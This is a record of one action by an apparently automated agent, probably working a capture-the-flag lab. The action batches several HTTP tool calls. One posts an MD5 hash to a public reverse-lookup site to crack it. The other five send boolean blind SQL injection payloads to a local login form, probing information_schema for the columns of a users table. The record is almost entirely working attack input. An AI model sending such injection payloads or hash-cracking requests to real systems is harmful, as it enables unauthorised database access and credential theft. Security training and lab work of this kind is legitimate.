# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"webmax_post","params":{"form":{"string":"7d39307ae824e70052c0aa16816a9b16"},"max-body-size":1024,"method":"POST","regexp-match":"(?is)(result|decoded|found|no match|not found)[^\u003c]{0,140}","timeout":25,"url":"https://md5.web-max.ca/index.php"},"reason":"web-max 表单 POST 反查","tool_name":"do_http_request"},{"identifier":"col_name","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND (SELECT COUNT(*) FROM information_schema.columns WHERE table_schema=DATABASE() AND table_name='users' AND column_name='name')=1 -- -"},"max-body-size":128,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"是否存在 name 列","tool_name":"do_http_request"},{"identifier":"col_flag","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND (SELECT COUNT(*) FROM information_schema.columns WHERE table_schema=DATABASE() AND table_name='users' AND column_name='flag')=1 -- -"},"max-body-size":128,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"是否存在 flag 列","tool_name":"do_http_request"},{"identifier":"col_note","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND (SELECT COUNT(*) FROM information_schema.columns WHERE table_schema=DATABASE() AND table_name='users' AND column_name='note')=1 -- -"},"max-body-size":128,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"是否存在 note 列","tool_name":"do_http_request"},{"identifier":"col_created","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND (SELECT COUNT(*) FROM information_schema.columns WHERE table_schema=DATABASE() AND table_name='users' AND column_name='created_at')=1 -- -"},"max-body-size":128,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"是否存在 created_at 列","tool_name":"do_http_request"},{"identifier":"col_fullname","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND (SELECT COUNT(*) FROM information_schema.columns WHERE table_schema=DATABASE() AND table_name='users' AND column_name='fullname')=1 -- -"},"max-body-size":128,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"是否存在 fullname 列","tool_name":"do_http_request"}],"identifier":"webmax_and_third_column"}
```

